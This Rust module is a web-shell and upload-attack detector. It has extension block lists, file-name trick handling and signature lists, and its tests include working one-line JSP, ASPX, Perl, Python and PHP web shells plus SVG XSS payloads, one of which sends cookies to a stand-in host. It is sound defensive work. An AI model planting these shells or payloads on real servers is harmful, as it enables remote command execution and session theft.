//! Web-shell defenses: dangerous upload file names (by extension, with the double-extension and
//! Windows/IIS tricks), web-shell code in uploaded or raw bodies (JSP/JSPX, ASP/ASPX/ASHX, PHP,
//! Perl/Python CGI), requests to scripts inside upload/static directories, and the classic
//! `shell.php?cmd=id` access pattern.

use super::Hit;
use super::rules::Rule;
use aho_corasick::AhoCorasick;
use std::sync::LazyLock;

/// Default `detect.upload_block_extensions`: types a web server runs from wherever the upload
/// lands (PHP, SSI, JSP, ASP/IIS handlers, CGI, Apache `.htaccess`, Tomcat `.war`). `py`, `sh` and
/// `jar` are left out: they are ordinary attachments on developer, LMS and support portals and no
/// web server executes them from an upload directory; add them back in the config where needed.
pub const DEFAULT_BLOCK_EXTENSIONS: &[&str] = &[
    "php", "php3", "php4", "php5", "php6", "php7", "php8", "phtml", "phar", "pht", "phps", "pgif",
    "shtml", "htaccess", "jsp", "jspx", "jspf", "jsw", "jsv", "asp", "aspx", "ashx", "asmx", "asa",
    "cer", "cdx", "cgi", "pl", "war",
];

/// Default `detect.upload_dirs`: places that hold user files and should never run code.
pub const DEFAULT_UPLOAD_DIRS: &[&str] = &[
    "/uploads/",
    "/upload/",
    "/files/",
    "/images/",
    "/static/",
    "/media/",
    "/wp-content/uploads/",
];

/// Extensions a web server executes when the file is requested (last extension).
const SCRIPT_EXT: &[&str] = &[
    "php", "php3", "php4", "php5", "php6", "php7", "php8", "phtml", "phar", "pht", "pgif", "shtml",
    "jsp", "jspx", "jspf", "jsw", "jsv", "asp", "aspx", "ashx", "asmx", "cgi",
];
/// Apache `AddHandler` runs these wherever they appear in the name (`x.php.jpg`).
const INNER_EXT: &[&str] = &[
    "php", "php3", "php4", "php5", "php6", "php7", "php8", "phtml", "phar", "pht",
];

/// Parameter names web shells take their command from.
const CMD_PARAMS: &[&str] = &[
    "cmd", "c", "exec", "execute", "command", "shell", "pass", "run", "x",
];

/// Strip the tricks that make `shell.php` look like something else, then return every extension
/// (lowercase) of the base name: `a.php.jpg` -> [php, jpg] (Apache multi-extension handlers run
/// the inner one). Handles NUL truncation (`a.php\0.jpg`, `a.php%00.jpg`), IIS `;` (`a.asp;.jpg`),
/// NTFS streams (`a.php::$DATA`, `a.asp:.jpg`) and trailing dots/spaces (`a.php. .`).
pub fn extensions(filename: &str) -> Vec<String> {
    let mut f = filename.to_ascii_lowercase();
    if let Some(p) = f.find("%00") {
        f.truncate(p);
    }
    let base = f.rsplit(['/', '\\']).next().unwrap_or("").to_string();
    let base = base.split(['\0', ';', ':']).next().unwrap_or("");
    let base = base.trim_end_matches(['.', ' ', '\t']);
    let mut parts = base.split('.');
    let first = parts.next().unwrap_or("");
    let mut exts: Vec<String> = parts
        .map(|p| p.trim_matches([' ', '\t']).to_string())
        .filter(|p| !p.is_empty())
        .collect();
    // ".htaccess" has no stem: the name itself is the extension.
    if first.is_empty() && exts.is_empty() && base.starts_with('.') {
        exts.push(base.trim_start_matches('.').to_string());
    }
    exts
}

pub struct Uploads {
    block_ext: Vec<String>,
    dirs: Vec<String>,
}

impl Uploads {
    pub fn new(block_ext: &[String], dirs: &[String]) -> Self {
        Self {
            block_ext: block_ext
                .iter()
                .map(|e| e.trim().trim_start_matches('.').to_ascii_lowercase())
                .filter(|e| !e.is_empty())
                .collect(),
            dirs: dirs
                .iter()
                .map(|d| {
                    let d = d.trim().to_ascii_lowercase();
                    let d = if d.starts_with('/') {
                        d
                    } else {
                        format!("/{d}")
                    };
                    if d.ends_with('/') { d } else { format!("{d}/") }
                })
                .collect(),
        }
    }

    /// The blocked extension a multipart file name carries, if any: the last extension, or a
    /// PHP-family one anywhere (`x.php.jpg` runs as PHP under Apache `AddHandler`).
    pub fn blocked_filename(&self, filename: &str) -> Option<String> {
        let exts = extensions(filename);
        let blocked = |e: &String| self.block_ext.iter().any(|b| b == e);
        exts.last()
            .filter(|e| blocked(e))
            .or_else(|| {
                exts.iter()
                    .find(|e| INNER_EXT.contains(&e.as_str()) && blocked(e))
            })
            .cloned()
    }

    /// A server-side script requested from an upload/static directory (`norm_path`: normalized).
    pub fn script_in_upload_dir(&self, norm_path: &str) -> bool {
        let p = norm_path.to_ascii_lowercase();
        let Some(last_slash) = p.rfind('/') else {
            return false;
        };
        let dir = &p[..=last_slash];
        let name = &p[last_slash + 1..];
        // An Apache double extension (`apache.php.jpeg`: an image name that runs as PHP) in any
        // directory named like an upload store (`/uploadfiles/`, `/user_uploads/`) counts too.
        let exts = extensions(name);
        let double = exts.len() >= 2
            && exts
                .last()
                .is_some_and(|e| !SCRIPT_EXT.contains(&e.as_str()))
            && exts[..exts.len() - 1]
                .iter()
                .any(|e| INNER_EXT.contains(&e.as_str()));
        script_name(name) && self.dirs.iter().any(|d| dir.contains(d.as_str()))
            || double && dir.split('/').any(|seg| seg.contains("upload"))
    }
}

fn script_name(seg: &str) -> bool {
    let exts = extensions(seg);
    exts.last()
        .is_some_and(|e| SCRIPT_EXT.contains(&e.as_str()))
        || exts.iter().any(|e| INNER_EXT.contains(&e.as_str()))
}

/// The path names an executable script (`/x/shell.php`, `/a.aspx;.jpg`).
pub fn script_path(norm_path: &str) -> bool {
    let p = norm_path.to_ascii_lowercase();
    script_name(p.rsplit('/').next().unwrap_or(""))
}

pub fn cmd_param(name: &str) -> bool {
    CMD_PARAMS.contains(&name.to_ascii_lowercase().as_str())
}

/// Web-shell markers that only make sense inside server-side code, per family. Each entry needs a
/// script opener (JSP `<%`/`<jsp:`, ASP `<%`/`runat=server`, CGI shebang) plus one dangerous call.
static JSP_CALLS: LazyLock<AhoCorasick> = LazyLock::new(|| {
    AhoCorasick::new([
        "runtime.getruntime",
        "getruntime()",
        "processbuilder",
        "defineclass",
        "classloader",
        "javax.crypto",
        "cipher.getinstance",
        "scriptenginemanager",
        "class.forname",
        "processimpl",
        "jndi:",
        "bcel",
    ])
    .expect("jsp")
});
static ASP_CALLS: LazyLock<AhoCorasick> = LazyLock::new(|| {
    AhoCorasick::new([
        "process.start",
        "system.diagnostics.process",
        "processstartinfo",
        "cmd.exe",
        "cmd /c",
        "wscript.shell",
        "shell.application",
        "eval(request",
        "eval request",
        "execute(request",
        "execute request",
        "executeglobal(request",
        "assembly.load",
        "system.reflection.assembly",
        "frombase64string(request",
        "rijndaelmanaged",
        "createinstance(",
        "jscript.eval",
        "\"unsafe\"",
        "'unsafe'",
    ])
    .expect("asp")
});
static CGI_CALLS: LazyLock<AhoCorasick> = LazyLock::new(|| {
    AhoCorasick::new([
        "system(",
        "exec(",
        "qx(",
        "qx{",
        "qx/",
        "`$",
        "popen(",
        "os.system",
        "subprocess",
        "os.popen",
        "pty.spawn",
        "param(",
        "cgi.fieldstorage",
        "query_string",
        "cmd.exe",
    ])
    .expect("cgi")
});

/// Web-shell code in an uploaded file or a raw body (`lower`: normalized lowercase text).
pub fn shell_content(lower: &str, out: &mut Vec<Hit>) {
    let b = lower.as_bytes();
    let hit = |out: &mut Vec<Hit>, rule: Rule, at: usize| {
        out.push(Hit {
            rule,
            start: at,
            end: (at + 80).min(b.len()),
        });
    };
    let scriptlet = memchr::memmem::find(b, b"<%");
    let jsp_tag = memchr::memmem::find(b, b"<jsp:");
    let runat = memchr::memmem::find(b, b"runat=");
    let asp_header = [
        "<%@ page language",
        "<%@page language",
        "<%@ webhandler",
        "<%@webhandler",
    ]
    .iter()
    .any(|m| lower.contains(m));
    if let Some(at) = scriptlet.or(jsp_tag) {
        if let Some(m) = JSP_CALLS.find(lower) {
            // JSP and ASP.NET share `<%`; the language header or .NET-only APIs decide.
            let rule = if asp_header || ASP_CALLS.is_match(lower) && !lower.contains("java.") {
                Rule::RceAspxShell
            } else {
                Rule::RceJspShell
            };
            hit(out, rule, at.min(m.start()));
            return;
        }
        if (asp_header || scriptlet.is_some())
            && let Some(m) = ASP_CALLS.find(lower)
        {
            hit(out, Rule::RceAspxShell, m.start());
            return;
        }
        // Request parameter fed into an execution sink, either order (`exec(request.getParameter`).
        if lower.contains("request.getparameter")
            && (lower.contains(".exec(") || lower.contains("eval("))
        {
            hit(out, Rule::RceJspShell, at);
            return;
        }
    }
    if let Some(at) = runat
        && ASP_CALLS.is_match(lower)
    {
        hit(out, Rule::RceAspxShell, at);
        return;
    }
    // CGI scripts: a Perl/Python/shell shebang at the very start plus an execution primitive.
    let t = lower.trim_start();
    let first_end = t.find('\n').unwrap_or(t.len());
    if t.starts_with("#!")
        && ["perl", "python", "/sh", "bash", "ruby"]
            .iter()
            .any(|i| t[..first_end].contains(i))
        && let Some(m) = CGI_CALLS.find(&t[first_end..])
    {
        let at = lower.len() - t.len() + first_end + m.start();
        hit(out, Rule::RceCgiShell, at);
        return;
    }
    // `<script language="php">` (PHP < 7 alternative opener).
    if let Some(p) = memchr::memmem::find(b, b"language=\"php\"")
        .or_else(|| memchr::memmem::find(b, b"language='php'"))
        .or_else(|| memchr::memmem::find(b, b"language=php"))
    {
        hit(out, Rule::RceWebshellUpload, p);
    }
}

/// Script in an uploaded SVG (`lower`: normalized lowercase text). An image is the one upload an
/// application serves back from its own origin without a second thought (avatars, logos), so the
/// script runs with the viewer's session: stored XSS. Plain drawings (Inkscape, Illustrator,
/// draw.io) carry none of these. HTML uploads are left alone: static sites and exported reports
/// carry scripts by design and are expected to be served from a separate origin.
pub fn active_content(lower: &str, out: &mut Vec<Hit>) {
    let b = lower.as_bytes();
    let find = |n: &str| memchr::memmem::find(b, n.as_bytes());
    if find("<svg").is_none() {
        return;
    }
    let mut hit = |at: usize| {
        out.push(Hit {
            rule: Rule::UploadActiveContent,
            start: at,
            end: (at + 80).min(b.len()),
        });
    };
    if let Some(at) = find("<script") {
        return hit(at);
    }
    // `javascript:` as a link or source (`href`, `xlink:href`, `src`, `action`, `formaction`).
    let mut i = 0;
    while let Some(p) = memchr::memmem::find(&b[i..], b"javascript:") {
        let at = i + p;
        i = at + 1;
        let mut from = at.saturating_sub(24);
        while !lower.is_char_boundary(from) {
            from += 1;
        }
        let Some(before) = lower[from..at]
            .trim_end_matches([' ', '\t', '\n', '\r', '"', '\''])
            .strip_suffix('=')
        else {
            continue;
        };
        let before = before.trim_end();
        if ["href", "src", "action", "formaction", "values", "to"]
            .iter()
            .any(|a| before.ends_with(a))
        {
            return hit(at);
        }
    }
    // Event handler attribute inside a tag: `<svg onload=`, `<rect\nonclick =`.
    let mut i = 0;
    while let Some(p) = memchr::memmem::find(&b[i..], b"on") {
        let at = i + p;
        i = at + 2;
        if at == 0
            || !matches!(
                b[at - 1],
                b' ' | b'\t' | b'\n' | b'\r' | b'/' | b'"' | b'\''
            )
        {
            continue;
        }
        let in_tag = match (lower[..at].rfind('<'), lower[..at].rfind('>')) {
            (Some(lt), Some(gt)) => lt > gt,
            (Some(_), None) => true,
            _ => false,
        };
        if !in_tag {
            continue;
        }
        let mut k = at + 2;
        while k < b.len() && b[k].is_ascii_lowercase() {
            k += 1;
        }
        if k - at < 5 {
            continue;
        }
        while k < b.len() && matches!(b[k], b' ' | b'\t' | b'\n' | b'\r') {
            k += 1;
        }
        if b.get(k) == Some(&b'=') {
            return hit(at);
        }
    }
    if let Some(at) = ["<iframe", "<embed", "<object"]
        .iter()
        .find_map(|t| find(t))
    {
        hit(at);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn script_in_svg_uploads() {
        let flagged = |doc: &str| {
            let mut out = Vec::new();
            active_content(&doc.to_lowercase(), &mut out);
            !out.is_empty()
        };
        for bad in [
            r#"<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>"#,
            r#"<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('//x/'+document.cookie)"/>"#,
            "<svg>\n<rect width=\"1\"\nonclick =\"x()\"/></svg>",
            r#"<svg><a xlink:href="javascript:alert(1)"><text>hi</text></a></svg>"#,
            r#"<svg><animate attributeName="href" values="javascript:alert(1)"/></svg>"#,
            r#"<svg><foreignObject><iframe src="//evil"></iframe></foreignObject></svg>"#,
        ] {
            assert!(flagged(bad), "{bad}");
        }
        for good in [
            r#"<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape" width="24" height="24"><path d="M0 0h24v24H0z" inkscape:connector-curvature="0" style="opacity:1"/><text>Click on = here, javascript: the good parts</text></svg>"#,
            r#"<svg><foreignObject><div xmlns="http://www.w3.org/1999/xhtml">Label</div></foreignObject></svg>"#,
            "PNG\u{1a}<script>binary noise without markup",
            "<!DOCTYPE html><html><body><script src=\"/app.js\"></script></body></html>",
        ] {
            assert!(!flagged(good), "{good}");
        }
    }

    #[test]
    fn filename_extensions() {
        for (f, e) in [
            ("shell.php", vec!["php"]),
            ("x.php.jpg", vec!["php", "jpg"]),
            ("x.PhP5", vec!["php5"]),
            ("a.php\0.jpg", vec!["php"]),
            ("a.php%00.jpg", vec!["php"]),
            ("a.asp;.jpg", vec!["asp"]),
            ("a.php::$DATA", vec!["php"]),
            ("a.aspx:.jpg", vec!["aspx"]),
            ("a.php. . ", vec!["php"]),
            ("../../x/a.jsp", vec!["jsp"]),
            ("C:\\x\\a.cer", vec!["cer"]),
            (".htaccess", vec!["htaccess"]),
            ("photo.jpg", vec!["jpg"]),
            ("report final.v2.pdf", vec!["v2", "pdf"]),
            ("README", vec![]),
        ] {
            assert_eq!(extensions(f), e, "{f:?}");
        }
    }

    #[test]
    fn default_block_list() {
        let list: Vec<String> = DEFAULT_BLOCK_EXTENSIONS
            .iter()
            .map(|s| s.to_string())
            .collect();
        let u = Uploads::new(&list, &[]);
        for f in [
            "shell.php",
            "x.phtml",
            "a.jsp",
            "a.aspx",
            "x.cgi",
            "x.pl",
            "app.war",
            ".htaccess",
        ] {
            assert!(u.blocked_filename(f).is_some(), "{f}");
        }
        // Ordinary attachments on dev / LMS / support portals.
        for f in ["homework.py", "install.sh", "plugin.jar", "notes.txt"] {
            assert_eq!(u.blocked_filename(f), None, "{f}");
        }
        // Operators add them back by listing them.
        let mut more = list.clone();
        more.extend(["py", ".sh", "JAR"].map(String::from));
        let u = Uploads::new(&more, &[]);
        for f in ["homework.py", "install.sh", "plugin.jar"] {
            assert!(u.blocked_filename(f).is_some(), "{f}");
        }
    }

    #[test]
    fn upload_dirs() {
        let u = Uploads::new(
            &[],
            &DEFAULT_UPLOAD_DIRS
                .iter()
                .map(|s| s.to_string())
                .collect::<Vec<_>>(),
        );
        assert!(u.script_in_upload_dir("/uploads/shell.php"));
        assert!(u.script_in_upload_dir("/wp-content/uploads/2026/12/x.php"));
        assert!(u.script_in_upload_dir("/static/a.aspx;.jpg"));
        assert!(u.script_in_upload_dir("/media/x.php.jpg"));
        assert!(u.script_in_upload_dir("/uploadfiles/apache.php.jpeg"));
        assert!(!u.script_in_upload_dir("/uploads/photo.jpg"));
        assert!(!u.script_in_upload_dir("/index.php"));
        assert!(!u.script_in_upload_dir("/blog/uploads.php"));
        assert!(script_path("/index.php"));
        assert!(!script_path("/api/users"));
    }

    fn ids(s: &str) -> Vec<&'static str> {
        let mut out = Vec::new();
        shell_content(&s.to_ascii_lowercase(), &mut out);
        out.iter().map(|h| h.rule.id()).collect()
    }

    #[test]
    fn shells() {
        for (s, id) in [
            (
                r#"<% Runtime.getRuntime().exec(request.getParameter("c")); %>"#,
                "rce-018",
            ),
            (
                r#"<%@ page import="java.io.*" %><% Process p = new ProcessBuilder("sh","-c",request.getParameter("cmd")).start(); %>"#,
                "rce-018",
            ),
            (
                r#"<%!class U extends ClassLoader{U(ClassLoader c){super(c);}public Class g(byte []b){return super.defineClass(b,0,b.length);}}%><%if (request.getMethod().equals("POST")){String k="e45e329feb5d925b";session.putValue("u",k);javax.crypto.Cipher c=javax.crypto.Cipher.getInstance("AES");}%>"#,
                "rce-018",
            ),
            (
                r#"<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="1.2"><jsp:scriptlet>Runtime.getRuntime().exec(request.getParameter("c"));</jsp:scriptlet></jsp:root>"#,
                "rce-018",
            ),
            (
                r#"<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe",Request["c"]); %>"#,
                "rce-019",
            ),
            (
                r#"<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>"#,
                "rce-019",
            ),
            (
                r#"<%@ WebHandler Language="C#" Class="H" %>using System;public class H : IHttpHandler { public void ProcessRequest(HttpContext c){ System.Reflection.Assembly.Load(Convert.FromBase64String(c.Request.Form["k"])).CreateInstance("U"); } }"#,
                "rce-019",
            ),
            (r#"<%eval request("pass")%>"#, "rce-019"),
            (
                r#"<script runat="server">void Page_Load(){ System.Diagnostics.Process.Start("cmd.exe", Request["c"]); }</script>"#,
                "rce-019",
            ),
            (
                "#!/usr/bin/perl\nuse CGI;\nmy $c = param('cmd');\nprint `$c`;\n",
                "rce-020",
            ),
            (
                "#!/usr/bin/env python3\nimport cgi, os\nf = cgi.FieldStorage()\nos.system(f.getvalue('c'))\n",
                "rce-020",
            ),
            (
                r#"<script language="php">system($_GET['c']);</script>"#,
                "rce-014",
            ),
        ] {
            assert_eq!(ids(s), vec![id], "{s}");
        }
        for s in [
            "<html><body><h1>Hello</h1><script src=\"app.js\"></script></body></html>",
            "<%= user.name %> ordered <%= order.items.length %> items",
            "<%@ page contentType=\"text/html;charset=UTF-8\" %><html><body>${message}</body></html>",
            "#!/bin/bash\necho \"build done\"\n",
            "id,name,email\n1,Ali,ali@example.com\n",
            "body { font-family: system-ui; } .exec { color: red; }",
            "function run() { return fetch('/api').then(r => r.json()); }",
        ] {
            assert!(ids(s).is_empty(), "{s}: {:?}", ids(s));
        }
    }
}
